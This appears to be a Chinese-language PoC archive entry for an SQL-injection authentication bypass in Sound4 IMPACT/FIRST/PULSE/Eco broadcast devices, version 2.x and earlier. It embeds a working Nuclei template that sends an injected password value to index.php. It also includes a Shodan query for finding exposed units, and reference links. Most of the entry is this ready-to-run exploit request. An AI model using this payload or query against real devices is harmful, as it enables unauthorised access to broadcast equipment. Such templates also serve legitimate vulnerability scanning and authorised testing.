---
title: 'sound4-password-auth-bypass: Sound4 IMPACT/FIRST/PULSE/Eco <=2.x - Authentication Bypass'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Sound4 IMPACT FIRST PULSE Eco
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-password-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/UaoOibcV0ZinzUycApSgMvZfjmeTqaEQizrCHoryzdE53M7mpcIOkB83qSy5zbLlkbM0rU9qy8Vc6QamEGuhnToS70KP_zqn7aCqgTbQ8xY-vPb9Li5LC1Cey4N1QKUazRhc_zAb
references:
- https://www.exploit-db.com/exploits/51171
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-hardcoded-credentials-authentication-bypass
- https://github.com/advisories/GHSA-8f9w-h853-42j2
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5726.php
- https://nvd.nist.gov/vuln/detail/CVE-2023-53960
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-password-auth-bypass.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-sql-injection-via-authentication-bypass
- https://forum.it.mk/threads/sound4-impact-first-pulse-eco-2-x-password-authentication-bypass.82648/
---

# sound4-password-auth-bypass: Sound4 IMPACT/FIRST/PULSE/Eco <=2.x - Authentication Bypass

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UaoOibcV0ZinzUycApSgMvZfjmeTqaEQizrCHoryzdE53M7mpcIOkB83qSy5zbLlkbM0rU9qy8Vc6QamEGuhnToS70KP_zqn7aCqgTbQ8xY-vPb9Li5LC1Cey4N1QKUazRhc_zAb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sound4 IMPACT FIRST PULSE Eco
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The application suffers from an SQL Injection vulnerability. Input passed through the 'password' POST parameter in 'index.php' is not properly sanitised before being returned to the user or used in SQL queries. This can be exploited to manipulate SQL queries by injecting arbitrary SQL code and bypass the authentication mechanism.

## PoC

```yaml
id: sound4-password-auth-bypass

info:
  name: Sound4 IMPACT/FIRST/PULSE/Eco <=2.x - Authentication Bypass
  author: r3Y3r53
  severity: high
  description: |
    The application suffers from an SQL Injection vulnerability. Input passed through the 'password' POST parameter in 'index.php' is not properly sanitised before being returned to the user or used in SQL queries. This can be exploited to manipulate SQL queries by injecting arbitrary SQL code and bypass the authentication mechanism.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5727.php
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:"SOUND4"
  tags: sound4,auth-bypass,sqli,misconfig,vuln

http:
  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username=test&password=%27%2Bjoxy--%2Bz

    host-redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - 'contains(body, "SOUND4 PULSE", "Network Diagnostic", "Disconnect")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100cba155198ad40530ea30915f9d51f744bc63fa33acfa775161408d07317294660220483b52b874e3d1963374ff6125b4196fc96f3b82ecb69f72cfcb5f6162a17997:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sound4-password-auth-bypass-sound4-impact-first-pulse-eco-2-x-authentication-bypass.yaml`](../../pocs/2025/2025_sound4-password-auth-bypass-sound4-impact-first-pulse-eco-2-x-authentication-bypass.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-password-auth-bypass.yaml
- https://www.exploit-db.com/exploits/51171
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-hardcoded-credentials-authentication-bypass
- https://github.com/advisories/GHSA-8f9w-h853-42j2
- https://www.zeroscience.mk/en/vulnerabilities/ZSL-2022-5726.php
- https://nvd.nist.gov/vuln/detail/CVE-2023-53960
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/sound4-impact-password-auth-bypass.yaml
- https://www.vulncheck.com/advisories/sound-impactfirstpulseeco-x-sql-injection-via-authentication-bypass
- https://forum.it.mk/threads/sound4-impact-first-pulse-eco-2-x-password-authentication-bypass.82648/
